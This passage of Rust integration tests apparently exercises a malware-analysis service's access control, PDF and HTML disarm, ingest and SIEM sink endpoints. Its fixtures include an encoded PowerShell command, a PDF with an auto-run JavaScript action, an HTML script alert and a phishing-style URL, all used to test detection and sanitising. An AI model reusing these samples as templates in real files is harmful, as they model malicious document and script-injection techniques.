        .uri("/submission/abc123")
        .body(Body::empty())
        .unwrap();
    let (st, _, deep_body) = h.send(req_deep).await;
    assert_eq!(st, StatusCode::OK);
    assert_eq!(deep_body, root_body);

    let (st, _, api_404) = h
        .json_req(Method::GET, "/api/v4/nonexistent/route/", None, None)
        .await;
    assert_eq!(st, StatusCode::NOT_FOUND);
    assert_eq!(api_404["api_status_code"], 404);
}

#[tokio::test]
async fn classification_enforcement_json_submit_batch_alerts_and_mcp_tools() {
    let h = TestHarness::new(false);
    let admin_cookie = h.login_admin().await;

    // Create TLP:CLEAR analyst user
    let (st, _, _) = h
        .json_req(
            Method::POST,
            "/api/v4/user/clear_analyst/",
            Some(&admin_cookie),
            Some(json!({
                "name": "Clear Analyst",
                "password": "clear-password",
                "classification": "TLP:CLEAR",
                "is_admin": false,
            })),
        )
        .await;
    assert_eq!(st, StatusCode::OK);

    let (st, headers, _) = h
        .json_req(
            Method::POST,
            "/api/v4/auth/login/",
            None,
            Some(json!({ "user": "clear_analyst", "password": "clear-password" })),
        )
        .await;
    assert_eq!(st, StatusCode::OK);
    let clear_cookie = headers
        .get(SET_COOKIE)
        .unwrap()
        .to_str()
        .unwrap()
        .split(';')
        .next()
        .unwrap()
        .to_string();

    // Admin submits a TLP:RED content payload with generate_alert=true
    let (st, _, red_sub) = h
        .json_req(
            Method::POST,
            "/api/v4/submit/",
            Some(&admin_cookie),
            Some(json!({
                "content": "powershell.exe -EncodedCommand ZQBjAGgAbwAgAGgAaQA=",
                "name": "secret.ps1",
                "params": {
                    "classification": "TLP:RED",
                    "description": "Top secret sample",
                    "generate_alert": true,
                }
            })),
        )
        .await;
    assert_eq!(st, StatusCode::OK);
    let red_sid = red_sub["api_response"]["sid"].as_str().unwrap().to_string();
    let red_sha = red_sub["api_response"]["files"][0]["sha256"]
        .as_str()
        .unwrap()
        .to_string();
    let _ = h
        .state
        .engine
        .wait_for_submission(&red_sid, Duration::from_secs(30))
        .await
        .expect("wait red sub");

    // Admin also submits a TLP:CLEAR URL payload
    let (st, _, url_sub) = h
        .json_req(
            Method::POST,
            "/api/v4/submit/",
            Some(&admin_cookie),
            Some(json!({
                "url": "https://phish.example/login",
                "name": "phish.url",
                "params": {
                    "classification": "TLP:CLEAR",
                    "generate_alert": true,
                }
            })),
        )
        .await;
    assert_eq!(st, StatusCode::OK);
    let clear_sid = url_sub["api_response"]["sid"].as_str().unwrap().to_string();
    let _ = h
        .state
        .engine
        .wait_for_submission(&clear_sid, Duration::from_secs(30))
        .await
        .expect("wait clear sub");

    // TLP:CLEAR analyst is blocked (403) from reading TLP:RED submission directly
    let (st, _, _) = h
        .json_req(
            Method::GET,
            &format!("/api/v4/submission/{red_sid}/"),
            Some(&clear_cookie),
            None,
        )
        .await;
    assert_eq!(st, StatusCode::FORBIDDEN);

    // TLP:CLEAR analyst only sees the TLP:CLEAR submission in listing
    let (st, _, list_clear) = h
        .json_req(
            Method::GET,
            "/api/v4/submission/",
            Some(&clear_cookie),
            None,
        )
        .await;
    assert_eq!(st, StatusCode::OK);
    assert_eq!(list_clear["api_response"]["total"], 1);
    assert_eq!(list_clear["api_response"]["items"][0]["sid"], clear_sid);

    // Admin submits by sha256 hash
    let (st, _, hash_sub) = h
        .json_req(
            Method::POST,
            "/api/v4/submit/",
            Some(&admin_cookie),
            Some(json!({ "sha256": red_sha })),
        )
        .await;
    assert_eq!(st, StatusCode::OK);
    let hash_sid = hash_sub["api_response"]["sid"]
        .as_str()
        .unwrap()
        .to_string();
    let _ = h
        .state
        .engine
        .wait_for_submission(&hash_sid, Duration::from_secs(30))
        .await
        .expect("wait hash sub");

    // Alert batch update
    let (st, _, batch_res) = h
        .json_req(
            Method::POST,
            "/api/v4/alert/batch/",
            Some(&admin_cookie),
            Some(json!({
                "alert_ids": [red_sid, clear_sid],
                "action": "label",
                "value": "BATCH_TAGGED",
            })),
        )
        .await;
    assert_eq!(st, StatusCode::OK);
    assert_eq!(batch_res["api_response"]["updated"], 2);

    // Exercise additional MCP tools as admin
    for (id, tool_name, arguments) in [
        (10, "search_submissions", json!({ "query": "*" })),
        (
            11,
            "search_alerts",
            json!({ "query": "labels:BATCH_TAGGED" }),
        ),
        (12, "get_submission", json!({ "sid": red_sid })),
        (13, "get_submission_summary", json!({ "sid": red_sid })),
        (14, "get_file_info", json!({ "sha256": red_sha })),
        (15, "hash_lookup", json!({ "hash": red_sha })),
        (
            16,
            "triage_alert",
            json!({
                "alert_id": clear_sid,
                "status": "ASSESS",
                "priority": "MEDIUM",
                "labels": ["MCP_TRIAGED"],
                "claim_ownership": true,
            }),
        ),
        (
            17,
            "search_signatures",
            json!({ "query": "status:DEPLOYED" }),
        ),
        (
            18,
            "add_badlist",
            json!({ "sha256": "b".repeat(64), "reason": "MCP badlist test" }),
        ),
        (
            19,
            "add_safelist",
            json!({ "signature_name": "Noisy_Rule", "reason": "MCP safelist test" }),
        ),
    ] {
        let (st, _, resp) = h
            .json_req(
                Method::POST,
                "/api/v4/mcp",
                Some(&admin_cookie),
                Some(json!({
                    "jsonrpc": "2.0",
                    "id": id,
                    "method": "tools/call",
                    "params": {
                        "name": tool_name,
                        "arguments": arguments,
                    }
                })),
            )
            .await;
        assert_eq!(st, StatusCode::OK, "MCP tool {tool_name} HTTP failed");
        assert_eq!(
            resp["result"]["isError"], false,
            "MCP tool {tool_name} returned error: {resp}"
        );
    }

    // User settings GET/POST
    let (st, _, _) = h
        .json_req(
            Method::POST,
            "/api/v4/user/settings/clear_analyst/",
            Some(&clear_cookie),
            Some(json!({ "theme": "light", "ttl": 14 })),
        )
        .await;
    assert_eq!(st, StatusCode::OK);
    let (st, _, settings) = h
        .json_req(
            Method::GET,
            "/api/v4/user/settings/clear_analyst/",
            Some(&clear_cookie),
            None,
        )
        .await;
    assert_eq!(st, StatusCode::OK);
    assert_eq!(settings["api_response"]["theme"], "light");
    assert_eq!(settings["api_response"]["ttl"], 14);
}

#[tokio::test]
async fn cdr_disarm_strelka_ingest_siem_sinks_and_new_mcp_tools() {
    let h = TestHarness::new(false);
    let admin_cookie = h.login_admin().await;

    // Create a non-admin TLP:CLEAR analyst for RBAC & classification checks
    let (st, _, _) = h
        .json_req(
            Method::POST,
            "/api/v4/user/eco_analyst/",
            Some(&admin_cookie),
            Some(json!({
                "name": "Eco Analyst",
                "password": "eco-password",
                "classification": "TLP:CLEAR",
                "is_admin": false,
            })),
        )
        .await;
    assert_eq!(st, StatusCode::OK);

    let (st, headers, _) = h
        .json_req(
            Method::POST,
            "/api/v4/auth/login/",
            None,
            Some(json!({ "user": "eco_analyst", "password": "eco-password" })),
        )
        .await;
    assert_eq!(st, StatusCode::OK);
    let analyst_cookie = headers
        .get(SET_COOKIE)
        .unwrap()
        .to_str()
        .unwrap()
        .split(';')
        .next()
        .unwrap()
        .to_string();

    // =========================================================================
    // 1. CDR Disarm Info & Sanitized Binary Download on Malicious PDF
    // =========================================================================
    let malicious_pdf = b"%PDF-1.7\n1 0 obj\n<< /Type /Catalog /Pages 2 0 R /OpenAction << /S /JavaScript /JS (app.alert('pwned')) >> >>\nendobj\n2 0 obj\n<< /Type /Pages /Kids [] /Count 0 >>\nendobj\n%%EOF\n";

    let boundary_pdf = "----GantryCdrPdfBoundary";
    let mp_pdf = build_multipart_body(
        boundary_pdf,
        &[("bin", "invoice_evil.pdf", malicious_pdf)],
        Some(r#"{"classification":"TLP:CLEAR","description":"Malicious PDF CDR test"}"#),
    );
    let req_pdf = Request::builder()
        .method(Method::POST)
        .uri("/api/v4/submit/")
        .header(COOKIE, &admin_cookie)
        .header(
            CONTENT_TYPE,
            format!("multipart/form-data; boundary={boundary_pdf}"),
        )
        .body(Body::from(mp_pdf))
        .unwrap();
    let (st, _, bytes) = h.send(req_pdf).await;
    assert_eq!(st, StatusCode::OK);
    let pdf_sub: Value = serde_json::from_slice(&bytes).unwrap();
    let pdf_sid = pdf_sub["api_response"]["sid"].as_str().unwrap().to_string();
    let pdf_sha = pdf_sub["api_response"]["files"][0]["sha256"]
        .as_str()
        .unwrap()
        .to_string();
    let _ = h
        .state
        .engine
        .wait_for_submission(&pdf_sid, Duration::from_secs(30))
        .await
        .expect("wait pdf submission");

    // 1a. GET /api/v4/file/disarm/{sha256}/info
    let (st, _, cdr_info) = h
        .json_req(
            Method::GET,
            &format!("/api/v4/file/disarm/{pdf_sha}/info/?name=invoice_evil.pdf"),
            Some(&admin_cookie),
            None,
        )
        .await;
    assert_eq!(st, StatusCode::OK, "CDR info failed: {cdr_info}");
    assert_eq!(cdr_info["api_response"]["supported"], true);
    assert_eq!(cdr_info["api_response"]["modified"], true);
    assert_eq!(cdr_info["api_response"]["engine"], "pdf-cdr");
    assert_eq!(cdr_info["api_response"]["mime"], "application/pdf");
    let disarmed_items = cdr_info["api_response"]["disarmed_items"]
        .as_array()
        .expect("disarmed_items array");
    assert!(
        !disarmed_items.is_empty(),
        "expected disarmed items for malicious PDF"
    );

    // 1b. GET /api/v4/file/disarm/{sha256} binary download
    let dl_req = Request::builder()
        .method(Method::GET)
        .uri(format!(
            "/api/v4/file/disarm/{pdf_sha}/?name=invoice_evil.pdf"
        ))
        .header(COOKIE, &admin_cookie)
        .body(Body::empty())
        .unwrap();
    let (st, dl_headers, sanitized_pdf) = h.send(dl_req).await;
    assert_eq!(st, StatusCode::OK);
    assert_eq!(
        dl_headers.get(CONTENT_TYPE).unwrap().to_str().unwrap(),
        "application/pdf"
    );
    let cd = dl_headers
        .get(CONTENT_DISPOSITION)
        .expect("Content-Disposition")
        .to_str()
        .unwrap();
    assert!(
        cd.starts_with("attachment; filename=\""),
        "unexpected Content-Disposition: {cd}"
    );
    assert_eq!(
        dl_headers
            .get("x-gantry-cdr-engine")
            .expect("X-Gantry-CDR-Engine")
            .to_str()
            .unwrap(),
        "pdf-cdr"
    );
    let disarmed_count: usize = dl_headers
        .get("x-gantry-cdr-disarmed-count")
        .expect("X-Gantry-CDR-Disarmed-Count")
        .to_str()
        .unwrap()
        .parse()
        .expect("numeric disarmed count");
    assert!(disarmed_count >= 1);
    assert!(sanitized_pdf.starts_with(b"%PDF-"));
    let sanitized_pdf_text = String::from_utf8_lossy(&sanitized_pdf);
    assert!(
        !sanitized_pdf_text.contains("/JavaScript"),
        "expected /JavaScript removed from sanitized PDF: {sanitized_pdf_text}"
    );
    assert!(
        !sanitized_pdf_text.contains("/OpenAction"),
        "expected /OpenAction removed from sanitized PDF: {sanitized_pdf_text}"
    );

    // 1c. Classification enforcement on CDR endpoints (TLP:RED file blocked for TLP:CLEAR user)
    let red_pdf = b"%PDF-1.7\n1 0 obj\n<< /OpenAction << /S /JavaScript /JS (1+1) >> >>\nendobj\n%RED-SECRET\n%%EOF\n";
    let mp_red = build_multipart_body(
        "----GantryRedPdf",
        &[("bin", "classified.pdf", red_pdf)],
        Some(r#"{"classification":"TLP:RED"}"#),
    );
    let req_red = Request::builder()
        .method(Method::POST)
        .uri("/api/v4/submit/")
        .header(COOKIE, &admin_cookie)
        .header(
            CONTENT_TYPE,
            "multipart/form-data; boundary=----GantryRedPdf",
        )
        .body(Body::from(mp_red))
        .unwrap();
    let (st, _, bytes) = h.send(req_red).await;
    assert_eq!(st, StatusCode::OK);
    let red_val: Value = serde_json::from_slice(&bytes).unwrap();
    let red_sid = red_val["api_response"]["sid"].as_str().unwrap().to_string();
    let red_sha = red_val["api_response"]["files"][0]["sha256"]
        .as_str()
        .unwrap()
        .to_string();
    let _ = h
        .state
        .engine
        .wait_for_submission(&red_sid, Duration::from_secs(30))
        .await
        .expect("wait red pdf");

    let (st, _, _) = h
        .json_req(
            Method::GET,
            &format!("/api/v4/file/disarm/{red_sha}/info/"),
            Some(&analyst_cookie),
            None,
        )
        .await;
    assert_eq!(st, StatusCode::FORBIDDEN);

    let red_dl = Request::builder()
        .method(Method::GET)
        .uri(format!("/api/v4/file/disarm/{red_sha}/"))
        .header(COOKIE, &analyst_cookie)
        .body(Body::empty())
        .unwrap();
    let (st, _, _) = h.send(red_dl).await;
    assert_eq!(st, StatusCode::FORBIDDEN);

    // =========================================================================
    // 2. Strelka-Inspired Fast-Path Ingress (`POST /api/v4/ingest/`)
    // =========================================================================

    // 2a. Benign text via multipart with persist=malicious_only -> NOT persisted
    let mp_benign = build_multipart_body(
        "----GantryIngestBenign",
        &[("file", "hello.txt", b"Just a harmless email body.\n")],
        None,
    );
    let req_benign = Request::builder()
        .method(Method::POST)
        .uri("/api/v4/ingest/?source=mail-gw&persist=malicious_only&timeout=30")
        .header(COOKIE, &admin_cookie)
        .header(
            CONTENT_TYPE,
            "multipart/form-data; boundary=----GantryIngestBenign",
        )
        .body(Body::from(mp_benign))
        .unwrap();
    let (st, _, bytes) = h.send(req_benign).await;
    assert_eq!(st, StatusCode::OK);
    let benign_ev: Value = serde_json::from_slice(&bytes).unwrap();
    assert_eq!(benign_ev["api_response"]["source"], "mail-gw");
    assert_eq!(benign_ev["api_response"]["file"]["name"], "hello.txt");
    assert_eq!(benign_ev["api_response"]["scan"]["malicious"], false);
    assert!(benign_ev["api_response"]["submission_id"].is_null());
    assert!(benign_ev["api_response"].get("cdr").is_none());

    // 2b. EICAR via multipart with persist=malicious_only -> PERSISTED
    let mp_eicar = build_multipart_body(
        "----GantryIngestEicar",
        &[("bin", "eicar_ingest.com", EICAR_BYTES)],
        None,
    );
    let req_eicar = Request::builder()
        .method(Method::POST)
        .uri("/api/v4/ingest/?source=mail-gw&persist=malicious_only&timeout=30")
        .header(COOKIE, &admin_cookie)
        .header(
            CONTENT_TYPE,
            "multipart/form-data; boundary=----GantryIngestEicar",
        )
        .body(Body::from(mp_eicar))
        .unwrap();
    let (st, _, bytes) = h.send(req_eicar).await;
    assert_eq!(st, StatusCode::OK);
    let eicar_ev: Value = serde_json::from_slice(&bytes).unwrap();
    assert_eq!(eicar_ev["api_response"]["scan"]["malicious"], true);
    assert!(eicar_ev["api_response"]["scan"]["score"].as_i64().unwrap() >= 1000);
    let persisted_sid = eicar_ev["api_response"]["submission_id"]
        .as_str()
        .expect("EICAR submission_id should be persisted");
    let (st, _, _) = h
        .json_req(
            Method::GET,
            &format!("/api/v4/submission/{persisted_sid}/"),
            Some(&admin_cookie),
            None,
        )
        .await;
    assert_eq!(st, StatusCode::OK);

    // 2c. HTML with <script> via JSON with cdr=true & persist=never -> inline CDR + sanitized_base64
    let evil_html = "<html><body><h1>Invoice</h1><script>alert('xss')</script></body></html>";
    let (st, _, html_ev) = h
        .json_req(
            Method::POST,
            "/api/v4/ingest/?source=icap-proxy&persist=never&cdr=true&timeout=30",
            Some(&admin_cookie),
            Some(json!({
                "content": evil_html,
                "name": "landing.html",
                "metadata": { "client_ip": "10.20.30.40" }
            })),
        )
        .await;
    assert_eq!(st, StatusCode::OK, "HTML ingest failed: {html_ev}");
    assert_eq!(html_ev["api_response"]["source"], "icap-proxy");
    assert!(html_ev["api_response"]["submission_id"].is_null());
    assert_eq!(html_ev["api_response"]["cdr"]["supported"], true);
    assert_eq!(html_ev["api_response"]["cdr"]["modified"], true);
    assert_eq!(html_ev["api_response"]["cdr"]["engine"], "html-svg-cdr");
    assert!(!html_ev["api_response"]["cdr"]["disarmed_items"]
        .as_array()
        .unwrap()
        .is_empty());
    let b64 = html_ev["api_response"]["sanitized_base64"]
        .as_str()
        .expect("sanitized_base64");
    let decoded_html_bytes = base64::engine::general_purpose::STANDARD
        .decode(b64.as_bytes())
        .expect("valid base64");
    let decoded_html = String::from_utf8_lossy(&decoded_html_bytes);
    assert!(
        !decoded_html.to_ascii_lowercase().contains("<script"),
        "expected <script> stripped from sanitized HTML: {decoded_html}"
    );
    assert!(decoded_html.contains("Invoice"));

    // 2d. Raw body upload to /api/v4/ingest/
    let raw_req = Request::builder()
        .method(Method::POST)
        .uri("/api/v4/ingest/?source=zeek&persist=never&name=raw_eicar.com")
        .header(COOKIE, &admin_cookie)
        .header(CONTENT_TYPE, "application/octet-stream")
        .body(Body::from(EICAR_BYTES))
        .unwrap();
    let (st, _, bytes) = h.send(raw_req).await;
    assert_eq!(st, StatusCode::OK);
    let raw_ev: Value = serde_json::from_slice(&bytes).unwrap();
    assert_eq!(raw_ev["api_response"]["scan"]["malicious"], true);
    assert_eq!(raw_ev["api_response"]["file"]["name"], "raw_eicar.com");
    assert!(raw_ev["api_response"]["submission_id"].is_null());

    // =========================================================================
    // 3. SIEM Sinks Management CRUD + Test + RBAC (`/api/v4/system/sinks/`)
    // =========================================================================

    // Non-admin cannot create sinks
    let (st, _, _) = h
        .json_req(
            Method::POST,
            "/api/v4/system/sinks/",
            Some(&analyst_cookie),
            Some(json!({
                "name": "Unauthorized Sink",
                "kind": "generic_webhook",
                "target": "https://example.invalid/hook",
                "min_score": 500,
                "enabled": true
            })),
        )
        .await;
    assert_eq!(st, StatusCode::FORBIDDEN);

    // Admin adds Elastic ECS NDJSON file sink (matching React UI's AddSinkPayload)
    let ndjson_path = h._dir.path().join("siem-ecs-test.ndjson");
    let ndjson_str = ndjson_path.to_string_lossy().to_string();
    let (st, _, created_ecs) = h
        .json_req(
            Method::POST,
            "/api/v4/system/sinks/",
            Some(&admin_cookie),
            Some(json!({
                "name": "Local ECS NDJSON",
                "kind": "elastic_ecs",
                "target": ndjson_str,
                "ndjson_path": ndjson_str,
                "index": "gantry-events",
                "min_score": 0,
                "enabled": true
            })),
        )
        .await;
    assert_eq!(st, StatusCode::OK, "add ECS sink failed: {created_ecs}");
    let ecs_id = created_ecs["api_response"]["id"]
        .as_str()
        .expect("sink id")
        .to_string();
    assert_eq!(created_ecs["api_response"]["kind"], "elastic_ecs");
    assert_eq!(created_ecs["api_response"]["sent_count"], 0);

    // Admin also adds CEF Syslog, Sentinel Webhook, and Generic Webhook sinks
    let (st, _, created_cef) = h
        .json_req(
            Method::POST,
            "/api/v4/system/sinks/",
            Some(&admin_cookie),
            Some(json!({
                "name": "Sentinel AMA Syslog",
                "kind": "cef_syslog",
                "target": "udp://127.0.0.1:5140",
                "host": "127.0.0.1",
                "port": 5140,
                "protocol": "udp",
                "min_score": 500,
                "enabled": true
            })),
        )
        .await;
    assert_eq!(st, StatusCode::OK);
    let cef_id = created_cef["api_response"]["id"]
        .as_str()
        .unwrap()
        .to_string();

    let (st, _, created_sentinel) = h
        .json_req(
            Method::POST,
            "/api/v4/system/sinks/",
            Some(&admin_cookie),
            Some(json!({
                "name": "Azure Sentinel DCR",
                "kind": "sentinel_webhook",
                "target": "https://sentinel.invalid/dcr",
                "url": "https://sentinel.invalid/dcr",
                "bearer_token": "super-secret-token",
                "min_score": 500,
                "enabled": true
            })),
        )
        .await;
    assert_eq!(st, StatusCode::OK);
    let sentinel_id = created_sentinel["api_response"]["id"]
        .as_str()
        .unwrap()
        .to_string();

    // GET /api/v4/system/sinks/ lists all 3 configured sinks (and leaks zero secrets)
    let (st, _, sinks_list) = h
        .json_req(
            Method::GET,
            "/api/v4/system/sinks/",
            Some(&admin_cookie),
            None,
        )
        .await;
    assert_eq!(st, StatusCode::OK);
    assert_eq!(sinks_list["api_response"].as_array().unwrap().len(), 3);
    assert!(!sinks_list.to_string().contains("super-secret-token"));

    // POST /api/v4/system/sinks/{id}/test/ dispatches synthetic test event to ECS NDJSON file
    let (st, _, test_resp) = h
        .json_req(
            Method::POST,
            &format!("/api/v4/system/sinks/{ecs_id}/test/"),
            Some(&admin_cookie),
            None,
        )
        .await;
    assert_eq!(st, StatusCode::OK);
    assert_eq!(test_resp["api_response"]["success"], true);

    let ndjson_content = std::fs::read_to_string(&ndjson_path).expect("read ecs ndjson");
    let first_line = ndjson_content.lines().next().expect("ndjson line");
    let ecs_doc: Value = serde_json::from_str(first_line).expect("valid ecs json");
    assert_eq!(ecs_doc["ecs"]["version"], "8.11.0");
    assert_eq!(ecs_doc["observer"]["vendor"], "Gantry");

    // Verify sent_count incremented to 1
    let (st, _, sinks_after) = h
        .json_req(
            Method::GET,
            "/api/v4/system/sinks/",
            Some(&admin_cookie),
            None,
        )
        .await;
    assert_eq!(st, StatusCode::OK);
    let ecs_status = sinks_after["api_response"]
        .as_array()
        .unwrap()
        .iter()
        .find(|s| s["id"] == ecs_id)
        .expect("ecs sink status");
    assert_eq!(ecs_status["sent_count"], 1);

    // =========================================================================
    // 4. MCP Expansion: `disarm_file` & `list_sinks` (14 tools total)
    // =========================================================================
    let (st, _, mcp_disarm) = h
        .json_req(
            Method::POST,
            "/api/v4/mcp",
            Some(&admin_cookie),
            Some(json!({
                "jsonrpc": "2.0",
                "id": 101,
                "method": "tools/call",
                "params": {
                    "name": "disarm_file",
                    "arguments": {
                        "sha256": pdf_sha,
                        "filename": "invoice_evil.pdf"
                    }
                }
            })),
        )
        .await;
    assert_eq!(st, StatusCode::OK);
    assert_eq!(mcp_disarm["result"]["isError"], false);
    let disarm_payload: Value =
        serde_json::from_str(mcp_disarm["result"]["content"][0]["text"].as_str().unwrap()).unwrap();
    assert_eq!(disarm_payload["modified"], true);
    assert_eq!(disarm_payload["engine"], "pdf-cdr");
    assert!(!disarm_payload["disarmed_items"]
        .as_array()
        .unwrap()
        .is_empty());

    let (st, _, mcp_sinks) = h
        .json_req(
            Method::POST,
            "/api/v4/mcp",
            Some(&admin_cookie),
            Some(json!({
                "jsonrpc": "2.0",
                "id": 102,
                "method": "tools/call",
                "params": {
                    "name": "list_sinks",
                    "arguments": {}
                }
            })),
        )
        .await;
    assert_eq!(st, StatusCode::OK);
    assert_eq!(mcp_sinks["result"]["isError"], false);
    let sinks_payload: Value =
        serde_json::from_str(mcp_sinks["result"]["content"][0]["text"].as_str().unwrap()).unwrap();
    assert_eq!(sinks_payload.as_array().unwrap().len(), 3);

    // DELETE sinks & verify removal
    for id in [ecs_id, cef_id, sentinel_id] {
        let (st, _, del) = h
            .json_req(
                Method::DELETE,
                &format!("/api/v4/system/sinks/{id}/"),
                Some(&admin_cookie),
                None,
            )
            .await;
        assert_eq!(st, StatusCode::OK);
        assert_eq!(del["api_response"]["success"], true);
    }

    let (st, _, sinks_empty) = h
        .json_req(
            Method::GET,
            "/api/v4/system/sinks/",
            Some(&admin_cookie),
            None,
        )
        .await;
    assert_eq!(st, StatusCode::OK);
    assert!(sinks_empty["api_response"].as_array().unwrap().is_empty());
}
